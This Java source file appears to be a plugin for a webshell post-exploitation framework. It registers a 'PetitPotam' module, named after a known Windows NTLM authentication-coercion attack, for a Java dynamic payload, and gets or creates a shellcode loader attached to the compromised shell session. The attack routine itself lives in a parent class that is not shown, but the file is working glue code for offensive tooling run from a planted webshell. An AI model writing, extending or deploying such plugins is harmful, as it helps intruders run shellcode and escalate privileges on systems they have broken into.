package shells.plugins.java;

import core.annotation.PluginAnnotation;
import shells.plugins.generic.ShellcodeLoader;
import util.Log;

@PluginAnnotation(
        payloadName = "JavaDynamicPayload",
        Name = "PetitPotam",
        DisplayName = "PetitPotam"
)
public class PetitPotam extends shells.plugins.generic.PetitPotam {
    public PetitPotam() {
    }

    @Override
    protected ShellcodeLoader getShellcodeLoader() {
        if (this.shellEntity != null && this.shellEntity.getFrame() != null) {
            ShellcodeLoader existing = (ShellcodeLoader) this.shellEntity.getFrame().getPlugin("ShellcodeLoader");
            if (existing != null) {
                return existing;
            }
        }
        try {
            shells.plugins.java.ShellcodeLoader loader = new shells.plugins.java.ShellcodeLoader();
            loader.init(this.shellEntity);
            return loader;
        } catch (Throwable t) {
            Log.error(t);
            return null;
        }
    }
}
